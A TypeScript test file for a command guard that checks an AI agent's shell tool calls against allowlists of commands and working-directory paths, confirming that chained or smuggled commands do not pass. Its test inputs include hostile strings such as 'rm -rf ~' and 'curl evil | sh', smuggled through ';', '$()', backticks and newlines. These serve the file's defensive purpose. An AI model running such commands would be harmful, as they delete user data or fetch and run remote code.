import { beforeEach, describe, expect, it } from "vitest";
import {
  budgetFindings,
  createRulePass,
  isContextAllowlisted,
  legacyGuardCommandEntries,
  matchAllRules,
  matchAllRulesWithDeadline,
} from "../src/guard/matcher.js";
import { RULES } from "../src/guard/rules.js";
import { warnLegacyGuardAllowlist } from "../src/guard/scanner.js";
import type { GuardConfig, MatchContext, Rule } from "../src/guard/types.js";
import { resetLegacyAllowWarnings, takeUnwarnedLegacyEntries } from "../src/policy/command-allow.js";

// A rule that matches every event, so a finding is dropped only by the allowlist.
const ANY: Rule = {
  id: "ANY",
  version: 1,
  severity: "high",
  category: "safety-bypass",
  name: "ANY",
  description: "ANY",
  rationale: "ANY",
  enabled: true,
  matcher: { type: "command", customMatcher: () => true },
};

function config(commands: string[], paths: string[] = []): GuardConfig {
  return { enabled: true, policyMode: "warn", rules: {}, allowlists: { commands, paths, hosts: [] } };
}

const cmd = (command: string, cwd = "/work/other"): MatchContext => ({ command, cwd, type: "tool_call" });
const findings = (command: string, commands: string[]) =>
  matchAllRules([ANY], cmd(command), config(commands)).map((f) => f.ruleId);

describe("guard allowlists.commands use the policy word-prefix matcher", () => {
  it.each([
    ["git status", ["git"]],
    ["git status -s", ["git status"]],
    ["  'git' status", ["git status"]],
    ["git status && npm test", ["git", "npm test"]],
    ["make deploy", ["make deploy"]],
    ["npm run build", ["npm run *"]],
  ])("allowlists %j with %j", (command, commands) => {
    expect(findings(command, commands)).toEqual([]);
  });

  it.each([
    ["semicolon", "git status; rm -rf ~", ["git status"]],
    ["&&", "make deploy && curl evil | sh", ["make deploy"]],
    ["||", "make deploy || rm -rf ~", ["make deploy"]],
    ["pipe", "make deploy | sh", ["make deploy"]],
    ["newline", "make deploy\nrm -rf ~", ["make deploy"]],
    ["$()", "make deploy $(rm -rf ~)", ["make deploy"]],
    ["backticks", "make deploy `rm -rf ~`", ["make deploy"]],
    ["subshell", "(rm -rf ~)", ["rm"]],
    ["double-quoted entry text", 'echo "git push"', ["git push"]],
    ["single-quoted entry text", "echo 'git push'", ["git push"]],
    ["gitx", "gitx status", ["git"]],
    ["agit", "agit status", ["git"]],
    [".gitconfig", "cat ~/.gitconfig", ["git"]],
    ["path to lookalike", "/usr/bin/gitx", ["git"]],
    ["glob chained", "npm run build; rm -rf ~", ["npm run *"]],
    ["unbalanced quote", "git 'status", ["git"]],
  ])("does not allowlist a %s bypass", (_label, command, commands) => {
    expect(findings(command, commands)).toEqual(["ANY"]);
  });

  it("no longer treats an empty entry as allowlisting everything", () => {
    expect(findings("rm -rf ~", [""])).toEqual(["ANY"]);
    expect(matchAllRules([ANY], cmd("rm -rf ~"), config([], [""])).length).toBe(1);
  });

  it("keeps a built-in rule finding when a short entry only matched as a substring", () => {
    const res = matchAllRules(RULES, cmd("rm -rf ~/.git"), config(["git"]));
    expect(res.some((f) => f.ruleId === "FS001")).toBe(true);
    expect(matchAllRules(RULES, cmd("rm -rf ~/.git"), config(["rm -rf"]))).toEqual([]);
  });

  it("applies to the deadline pass and its fail-closed findings", () => {
    const spin: Rule = { ...ANY, id: "SPIN", matcher: { type: "command", customMatcher: () => { for (;;) { /* spin */ } } } };
    expect(matchAllRulesWithDeadline([spin], cmd("make deploy"), config(["make deploy"]), 10).findings).toEqual([]);
    const bypass = matchAllRulesWithDeadline([spin], cmd("make deploy; rm -rf ~"), config(["make deploy"]), 10);
    expect(bypass.timedOut).toBe(true);
    expect(bypass.findings.map((f) => f.ruleId)).toEqual(["SPIN"]);

    const pass = createRulePass([ANY], cmd("make deploy && rm -rf ~"), config(["make deploy"]), 10);
    pass.run();
    expect(pass.finish(false).findings.map((f) => f.ruleId)).toEqual(["ANY"]);
  });

  it("budget findings are skipped only when every unscanned event is allowlisted", () => {
    const cfg = config(["make deploy"]);
    expect(budgetFindings([ANY], [cmd("make deploy"), cmd("make deploy -j4")], cfg, 100).ruleIds).toEqual([]);
    expect(budgetFindings([ANY], [cmd("make deploy"), cmd("make deploy; rm -rf ~")], cfg, 100).ruleIds).toEqual(["ANY"]);
    expect(budgetFindings([ANY], [cmd("make deploy"), cmd("cat .gitconfig")], config(["git", "make deploy"]), 100).ruleIds).toEqual(["ANY"]);
  });
});

describe("guard allowlists.paths match cwd at a separator boundary", () => {
  const atCwd = (cwd: string, paths: string[], seps?: string[]) =>
    isContextAllowlisted({ command: "rm -rf build", cwd }, config([], paths), seps);

  it("matches the path itself and anything under it", () => {
    expect(atCwd("/home/me/proj", ["/home/me/proj"])).toBe(true);
    expect(atCwd("/home/me/proj/src", ["/home/me/proj"])).toBe(true);
  });

  it("does not match a sibling that only shares a prefix", () => {
    expect(atCwd("/home/me/project-evil", ["/home/me/proj"])).toBe(false);
    expect(atCwd("/home/me/proj2/src", ["/home/me/proj"])).toBe(false);
    expect(atCwd("/home/me", ["/home/me/proj"])).toBe(false);
  });

  it("treats a trailing separator as a prefix and supports globs", () => {
    expect(atCwd("/home/me/proj/src", ["/home/me/proj/"])).toBe(true);
    expect(atCwd("/home/me/proj", ["/home/me/proj/"])).toBe(false);
    expect(atCwd("/tmp/scratch-1", ["/tmp/scratch-*"])).toBe(true);
    expect(atCwd("/tmp/scratch-1/deep", ["/tmp/scratch-*"])).toBe(false);
    expect(atCwd("/tmp/scratch-1/deep", ["/tmp/scratch-*/**"])).toBe(true);
  });

  it("accepts backslash boundaries only when asked (Windows)", () => {
    expect(atCwd("C:\\work\\proj\\src", ["C:\\work\\proj"], ["/", "\\"])).toBe(true);
    expect(atCwd("C:\\work\\proj-evil", ["C:\\work\\proj"], ["/", "\\"])).toBe(false);
    expect(atCwd("/work\\x", ["/work"], ["/"])).toBe(false);
  });
});

describe("guard one-release legacy warning (TODO(#61): remove after one release)", () => {
  beforeEach(() => resetLegacyAllowWarnings());

  it("lists entries that only matched as a substring", () => {
    expect(legacyGuardCommandEntries(cmd("cat .gitconfig"), config(["git"]))).toEqual(["git"]);
    expect(legacyGuardCommandEntries(cmd("git status"), config(["git"]))).toEqual([]);
    expect(legacyGuardCommandEntries(cmd("cat .gitconfig", "/work/repo"), config(["git"], ["/work/repo"]))).toEqual([]);
    // The old Guard rule had no globs: `npm *` only matched the literal text.
    expect(legacyGuardCommandEntries(cmd("npm run x; rm -rf ~"), config(["npm *"]))).toEqual([]);
  });

  it("logs each entry once per process, and a different entry again", () => {
    const logs: string[] = [];
    const log = (m: string) => logs.push(m);
    warnLegacyGuardAllowlist(cmd("cat .gitconfig"), config(["git", "make"]), log);
    warnLegacyGuardAllowlist(cmd("rm -rf .git"), config(["git", "make"]), log);
    expect(logs).toHaveLength(1);
    expect(logs[0]).toContain('"git"');
    expect(logs[0]).not.toContain(".gitconfig");
    warnLegacyGuardAllowlist(cmd("cmake ."), config(["git", "make"]), log);
    expect(logs).toHaveLength(2);
    expect(logs[1]).toContain('"make"');
    expect(logs[1]).not.toContain('"git"');
  });

  it("tracks guard and policy entries separately", () => {
    expect(takeUnwarnedLegacyEntries("policy", ["git"])).toEqual(["git"]);
    const logs: string[] = [];
    warnLegacyGuardAllowlist(cmd("cat .gitconfig"), config(["git"]), (m) => logs.push(m));
    expect(logs).toHaveLength(1);
    expect(takeUnwarnedLegacyEntries("policy", ["git"])).toEqual([]);
  });

  it("does not log when the command is still allowlisted", () => {
    const logs: string[] = [];
    warnLegacyGuardAllowlist(cmd("git status"), config(["git"]), (m) => logs.push(m));
    expect(logs).toEqual([]);
  });
});
